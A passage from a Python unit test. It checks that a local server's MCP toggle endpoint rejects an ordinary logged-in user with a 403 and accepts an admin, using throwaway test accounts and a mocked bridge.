                if isinstance(node, ast.Assign):
                    for tgt in node.targets:
                        if isinstance(tgt, ast.Name) and tgt.id == "ADMIN_ROUTES":
                            admin_tuple = ast.literal_eval(node.value)
            self.assertIsInstance(admin_tuple, tuple)
            self.assertIn("/api/tizi/mcp/toggle", admin_tuple)
            self.assertTrue("/api/tizi/mcp/toggle".startswith(admin_tuple))
            return

        import server as app

        self.assertIn("/api/tizi/mcp/toggle", app.ADMIN_ROUTES)
        self.assertTrue("/api/tizi/mcp/toggle".startswith(app.ADMIN_ROUTES))

        old_auth = app.AUTH
        try:
            import protected as _protected
            auth_dir = self.tmp_path / "auth_data"
            auth_dir.mkdir(parents=True, exist_ok=True)
            salt = "00112233445566778899aabbccddeeff"
            users_payload = {
                "users": [
                    {
                        "username": "normal_user",
                        "display": "普通造价员",
                        "role": "user",
                        "salt": salt,
                        "hash": app.auth.password_hash("UserPass123!@#", salt),
                    },
                    {
                        "username": "admin_user",
                        "display": "系统管理员",
                        "role": app.auth.ADMIN,
                        "salt": salt,
                        "hash": app.auth.password_hash("AdminPass123!@#", salt),
                    },
                ]
            }
            _protected.write_text(auth_dir / "users.json", json.dumps(users_payload, ensure_ascii=False))
            test_auth = app.auth.UserStore(auth_dir)
            app.AUTH = test_auth

            srv = app.LocalServer(("127.0.0.1", 0), app.Handler)
            port = srv.server_address[1]
            t = threading.Thread(target=srv.serve_forever, daemon=True)
            t.start()
            try:
                jar = CookieJar()
                opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
                origin = f"http://127.0.0.1:{port}"

                # 1) 普通用户登录并调 /api/tizi/mcp/toggle -> 必须 403
                login_req = urllib.request.Request(
                    f"{origin}/api/auth/login",
                    data=json.dumps({"username": "normal_user", "password": "UserPass123!@#"}).encode("utf-8"),
                    headers={"Content-Type": "application/json", "X-Agent-Demo": "1", "Origin": origin},
                    method="POST",
                )
                with opener.open(login_req, timeout=5) as resp:
                    self.assertEqual(resp.status, 200)

                toggle_req = urllib.request.Request(
                    f"{origin}/api/tizi/mcp/toggle",
                    data=json.dumps({"server_id": "rapid_onnx_ocr", "enabled": False}).encode("utf-8"),
                    headers={"Content-Type": "application/json", "X-Agent-Demo": "1", "Origin": origin},
                    method="POST",
                )
                with self.assertRaises(urllib.error.HTTPError) as ctx:
                    opener.open(toggle_req, timeout=5)
                self.assertEqual(ctx.exception.code, 403)

                # 2) 管理员登录并调 /api/tizi/mcp/toggle -> 不被 403 阻断
                admin_jar = CookieJar()
                admin_opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(admin_jar))
                admin_login = urllib.request.Request(
                    f"{origin}/api/auth/login",
                    data=json.dumps({"username": "admin_user", "password": "AdminPass123!@#"}).encode("utf-8"),
                    headers={"Content-Type": "application/json", "X-Agent-Demo": "1", "Origin": origin},
                    method="POST",
                )
                with admin_opener.open(admin_login, timeout=5) as resp:
                    self.assertEqual(resp.status, 200)

                mock_bridge = MagicMock()
                mock_bridge.toggle_server.return_value = {"ok": True, "server_id": "rapid_onnx_ocr", "enabled": False}
                with patch("tizi.api.routes._get_mcp_bridge_safe", return_value=mock_bridge):
                    admin_toggle = urllib.request.Request(
                        f"{origin}/api/tizi/mcp/toggle",
                        data=json.dumps({"server_id": "rapid_onnx_ocr", "enabled": False}).encode("utf-8"),
                        headers={"Content-Type": "application/json", "X-Agent-Demo": "1", "Origin": origin},
                        method="POST",
                    )
                    with admin_opener.open(admin_toggle, timeout=5) as resp:
                        self.assertEqual(resp.status, 200)
                        body_json = json.loads(resp.read().decode("utf-8"))
                        self.assertTrue(body_json["ok"])
            finally:
                srv.shutdown()
                srv.server_close()
        finally:
            app.AUTH = old_auth


if __name__ == "__main__":
    unittest.main(verbosity=2)
